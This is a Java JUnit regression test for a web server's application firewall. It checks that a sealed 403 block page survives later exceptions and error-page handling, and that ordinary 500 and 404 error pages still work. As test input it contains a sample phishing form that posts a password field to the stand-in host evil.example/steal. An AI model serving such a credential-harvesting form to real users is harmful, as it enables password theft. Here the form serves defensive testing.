package com.openweb.owc.tests;

import static org.assertj.core.api.Assertions.assertThat;

import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;

import jakarta.servlet.http.HttpServlet;
import jakarta.servlet.http.HttpServletRequest;
import jakarta.servlet.http.HttpServletResponse;

import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import com.openweb.owc.bootstrap.OwcServer;
import com.openweb.owc.bootstrap.OwcServerBuilder;
import com.openweb.owc.core.lifecycle.LifecycleState;

/**
 * R9-CROSS-01 回归：WAF 边界 block 封口（{@code ResponseImpl.sealAfterWafBlock}）后应用抛异常 / 调
 * {@code sendError}，且配置了 {@code <error-page>}。
 *
 * <p>修复前：{@code ContainerAdapter.handleFailure} → {@code prepareForErrorDispatch()} 清掉 WAF 403 页并设 500，
 * error-page 写入又被封口吞掉 → 客户端收到 {@code 500 len=0}（带 {@code X-OWC-WAF: blocked}）。
 * 修复后：保留已封口的 WAF 403 拦截页（完整 block 页、无应用数据/错误页内容），不派发 error-page、不改 500。
 * 同时验证：无 error-page 场景不变；普通 error-page（500/404、异常类型映射）、默认 500/404 均不回归。</p>
 */
class R9FixWafSealErrorPageTest {

    @TempDir
    Path tempDir;

    private OwcServer server;

    private static final String PHISH = "<html><body><form method=\"post\" action=\"https://evil.example/steal\">"
            + "<input name=\"pwd\"></form>";

    private static final String BLOCK_MARKER = "blocked by OWC WAF";

    public static class FlushPhishThenThrowServlet extends HttpServlet {
        private static final long serialVersionUID = 1L;

        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/html;charset=UTF-8");
            resp.getOutputStream().write(PHISH.getBytes(StandardCharsets.UTF_8));
            resp.getOutputStream().flush(); // WAF 边界 → 403 block + seal
            throw new RuntimeException("boom-after-block");
        }
    }

    public static class FlushPhishThenSendErrorServlet extends HttpServlet {
        private static final long serialVersionUID = 1L;

        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/html;charset=UTF-8");
            resp.getOutputStream().write(PHISH.getBytes(StandardCharsets.UTF_8));
            resp.getOutputStream().flush(); // WAF 边界 → 403 block + seal
            resp.sendError(500, "after-block"); // committed → IllegalStateException → handleFailure
        }
    }

    public static class PlainThrowServlet extends HttpServlet {
        private static final long serialVersionUID = 1L;

        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) {
            throw new RuntimeException("plain-boom");
        }
    }

    public static class PlainSendErrorServlet extends HttpServlet {
        private static final long serialVersionUID = 1L;

        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.sendError(500, "plain-senderr");
        }
    }

    public static class ErrPageServlet extends HttpServlet {
        private static final long serialVersionUID = 1L;

        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/plain;charset=UTF-8");
            resp.getWriter().write("CUSTOM-ERROR-PAGE");
        }
    }

    public static class Err404PageServlet extends HttpServlet {
        private static final long serialVersionUID = 1L;

        @Override
        protected void doGet(HttpServletRequest req, HttpServletResponse resp) throws IOException {
            resp.setContentType("text/plain;charset=UTF-8");
            resp.getWriter().write("CUSTOM-404-PAGE");
        }
    }

    @AfterEach
    void tearDown() throws Exception {
        if (server != null) {
            if (server.getState() == LifecycleState.STARTED) {
                server.stop();
            }
            if (server.getState() != LifecycleState.DESTROYED) {
                server.destroy();
            }
            server = null;
        }
    }

    private void start(boolean withErrorPage) throws Exception {
        Path conf = tempDir.resolve("conf");
        Files.createDirectories(conf);
        Path cfg = conf.resolve("server.json");
        Files.writeString(cfg, """
                { "waf": { "enabled": true, "mode": "block", "anomalyThreshold": 4,
                    "response": { "enabled": true, "crs": true, "phishing": true } } }
                """, StandardCharsets.UTF_8);
        OwcServerBuilder b = OwcServerBuilder.create().baseDir(tempDir).configFile(cfg).port(0)
                .webapp(ctx -> {
                    ctx.addServlet("throw", FlushPhishThenThrowServlet.class).addMapping("/throw");
                    ctx.addServlet("senderr", FlushPhishThenSendErrorServlet.class).addMapping("/senderr");
                    ctx.addServlet("err", ErrPageServlet.class).addMapping("/errpage");
                    ctx.addServlet("err404", Err404PageServlet.class).addMapping("/err404");
                    ctx.addServlet("boom", PlainThrowServlet.class).addMapping("/boom");
                    ctx.addServlet("plainsenderr", PlainSendErrorServlet.class).addMapping("/plain-senderr");
                });
        if (withErrorPage) {
            b.context(sc -> sc.addErrorPage(500, "/errpage")
                    .addErrorPage(IllegalStateException.class, "/errpage")
                    .addErrorPage(404, "/err404"));
        }
        server = b.start();
    }

    /** 已封口的 WAF 403 拦截页：完整 block 页、无应用/错误页数据、无应用污染。 */
    private static void assertSealedWaf403(H2TestClient.Response r, String label) {
        assertThat(r.status).as(label + ": sealed WAF block must stay 403").isEqualTo(403);
        assertThat(r.header("x-owc-waf")).as(label + ": X-OWC-WAF header").isEqualTo("blocked");
        assertThat(r.endStream).as(label + ": response must end cleanly (END_STREAM)").isTrue();
        assertThat(r.rstError).as(label + ": no RST_STREAM").isEqualTo(-1);
        String body = r.bodyText();
        assertThat(body).as(label + ": full WAF block page").contains("403 Forbidden").contains(BLOCK_MARKER)
                .contains("<!DOCTYPE html>").contains("</html>");
        assertThat(r.body.size()).as(label + ": full WAF block page size (~202-203 bytes)")
                .isBetween(150, 280);
        assertThat(body).as(label + ": no application data / no error-page content")
                .doesNotContain("evil.example").doesNotContain("CUSTOM-ERROR-PAGE")
                .doesNotContain("CUSTOM-404-PAGE").doesNotContain("plain-boom");
    }

    private String readWafLog() throws Exception {
        Path logFile = tempDir.resolve("logs/waf.log");
        long deadline = System.currentTimeMillis() + 3_000;
        String log = "";
        while (System.currentTimeMillis() < deadline) {
            if (Files.exists(logFile)) {
                log = Files.readString(logFile, StandardCharsets.UTF_8);
                if (log.contains("\"action\":\"blocked\"")) {
                    return log;
                }
            }
            Thread.sleep(20);
        }
        return log;
    }

    @Test
    void sealedBlockKeepsWaf403DespiteThrowOrSendErrorWhenErrorPageIsConfigured() throws Exception {
        start(true);
        try (H2TestClient client = new H2TestClient(server.port())) {
            client.connectPriorKnowledge();

            // 1) 边界 block 封口后抛异常 → 仍 403 WAF block 页（修复前：500 len=0）
            client.sendGet(1, "/throw");
            H2TestClient.Response thrown = client.awaitEnd(1, 8_000);
            assertSealedWaf403(thrown, "throw+error-page");

            // 2) 边界 block 封口后 sendError(500)（已提交 → ISE → handleFailure）→ 仍 403 WAF block 页
            client.sendGet(3, "/senderr");
            H2TestClient.Response sendErr = client.awaitEnd(3, 8_000);
            assertSealedWaf403(sendErr, "sendError+error-page");

            // 3) 同一服务重复触发仍一致
            client.sendGet(5, "/throw");
            assertSealedWaf403(client.awaitEnd(5, 8_000), "throw+error-page repeat");

            // 4) 普通 500 error-page 不回归：throw → 500 + CUSTOM-ERROR-PAGE
            client.sendGet(7, "/boom");
            H2TestClient.Response boom = client.awaitEnd(7, 8_000);
            assertThat(boom.status).as("plain throw with <error-page>500> must still be 500").isEqualTo(500);
            assertThat(boom.bodyText()).as("plain throw dispatches custom error-page").isEqualTo("CUSTOM-ERROR-PAGE");

            // 5) 普通 sendError(500) error-page 不回归
            client.sendGet(9, "/plain-senderr");
            H2TestClient.Response plainSendErr = client.awaitEnd(9, 8_000);
            assertThat(plainSendErr.status).as("plain sendError(500) must still be 500").isEqualTo(500);
            assertThat(plainSendErr.bodyText()).isEqualTo("CUSTOM-ERROR-PAGE");

            // 6) 普通 404 error-page 不回归
            client.sendGet(11, "/does-not-exist");
            H2TestClient.Response notFound = client.awaitEnd(11, 8_000);
            assertThat(notFound.status).as("unmapped path with <error-page>404> must still be 404").isEqualTo(404);
            assertThat(notFound.bodyText()).isEqualTo("CUSTOM-404-PAGE");
        }
        String log = readWafLog();
        assertThat(log).as("WAF audit log still records blocked events").contains("\"action\":\"blocked\"");
    }

    @Test
    void sealedBlockKeepsWaf403WithoutErrorPageAndPlain500And404StayUnchanged() throws Exception {
        start(false);
        try (H2TestClient client = new H2TestClient(server.port())) {
            client.connectPriorKnowledge();

            // 无 error-page：边界 block 后 throw / sendError → 403 block 页（行为不变）
            client.sendGet(1, "/throw");
            assertSealedWaf403(client.awaitEnd(1, 8_000), "throw without error-page");
            client.sendGet(3, "/senderr");
            assertSealedWaf403(client.awaitEnd(3, 8_000), "sendError without error-page");

            // 无 error-page：普通 500 → 默认错误体（非 WAF 页）
            client.sendGet(5, "/boom");
            H2TestClient.Response boom = client.awaitEnd(5, 8_000);
            assertThat(boom.status).isEqualTo(500);
            assertThat(boom.bodyText()).as("default 500 body").contains("500").contains("Internal Server Error")
                    .doesNotContain(BLOCK_MARKER);

            // 无 error-page：普通 404 → 404（非 WAF 页）
            client.sendGet(7, "/does-not-exist");
            H2TestClient.Response notFound = client.awaitEnd(7, 8_000);
            assertThat(notFound.status).isEqualTo(404);
            assertThat(notFound.bodyText()).as("default 404 body").contains("404")
                    .doesNotContain(BLOCK_MARKER);
        }
    }
}
